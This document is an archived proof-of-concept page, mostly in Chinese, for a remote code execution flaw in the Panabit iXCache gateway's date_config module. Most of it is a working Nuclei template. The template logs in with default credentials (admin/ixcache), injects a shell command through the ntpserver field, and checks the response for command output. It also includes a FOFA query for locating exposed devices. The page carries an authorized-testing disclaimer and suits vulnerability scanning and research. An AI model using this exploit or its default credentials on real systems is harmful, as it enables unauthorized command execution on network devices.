---
title: 'panabit-ixcache-rce: Panabit iXCache date_config - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit iXCache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/panabit-ixcache-rce.yaml
biupoc_url: https://poc.biu.life/ti/JlLThukrZuH28U7i-xzhwJ8AnfhHeCowf3jQKrMCZwjEBKMttWfjMBDOJm-z1DGLo46skDBwDy2rM7U5TP86gCEizfEja6Fb4vQEBOh-oV1Ppr5GMPMpJOo
references:
- https://s4e.io/tools/panabit-ixcache-remote-code-execution
- https://github.com/0day404/HV-2024-POC/blob/main/Panabit%20iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/iot/Panabit-iXCache-date_config-%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/646610392
- https://cn-sec.com/archives/1922739.html
- https://github.com/zan8in/pocwiki/blob/main/Panabit_iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://github.com/zeroChen00/exp-poc/blob/main/Panabit-iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://cve.imfht.com/poc_detail/1f5b0f03389a58f9d4041ee0732c45c85e5b0f63
---

# panabit-ixcache-rce: Panabit iXCache date_config - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JlLThukrZuH28U7i-xzhwJ8AnfhHeCowf3jQKrMCZwjEBKMttWfjMBDOJm-z1DGLo46skDBwDy2rM7U5TP86gCEizfEja6Fb4vQEBOh-oV1Ppr5GMPMpJOo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit iXCache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Panabit iXCache date_config module has command splicing, resulting in the execution of arbitrary commands.

## PoC

```yaml
id: panabit-ixcache-rce

info:
  name: Panabit iXCache date_config - Remote Code Execution
  author: momika233
  severity: critical
  description: |
    Panabit iXCache date_config module has command splicing, resulting in the execution of arbitrary commands.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/Panabit%20iXCache%20date_config%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/Panabit/Panabit%20iXCache%20date_config%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  metadata:
    max-request: 2
    fofa-query: title="iXCache"
    veified: true
  tags: panabit,rce,ixcache,intrusive,iot,vuln

http:
  - raw:
      - |
        POST /login/userverify.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}
      - |
        POST /cgi-bin/Maintain/date_config HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        ntpserver=0.0.0.0;whoami&year=2021&month=08&day=14&hour=17&minute=04&second=50&tz=Asiz&bcy=Shanghai&ifname=fxp1

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - ixcache

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+) gid=([0-9(a-z)]+) groups=([0-9(a-z)]+)"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009b84cb1163b3afacdddd8dc72bba923c29631de8470ee535900ef4b4880bd4aa022024745ef8b95239936ece8ae232c22c0b6501d49c2bf6465517c8a0dc84242a2e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_panabit-ixcache-rce-panabit-ixcache-date-config-remote-code-execution.yaml`](../../pocs/2025/2025_panabit-ixcache-rce-panabit-ixcache-date-config-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/panabit-ixcache-rce.yaml
- https://s4e.io/tools/panabit-ixcache-remote-code-execution
- https://github.com/0day404/HV-2024-POC/blob/main/Panabit%20iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/iot/Panabit-iXCache-date_config-%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/646610392
- https://cn-sec.com/archives/1922739.html
- https://github.com/zan8in/pocwiki/blob/main/Panabit_iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://github.com/zeroChen00/exp-poc/blob/main/Panabit-iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://cve.imfht.com/poc_detail/1f5b0f03389a58f9d4041ee0732c45c85e5b0f63
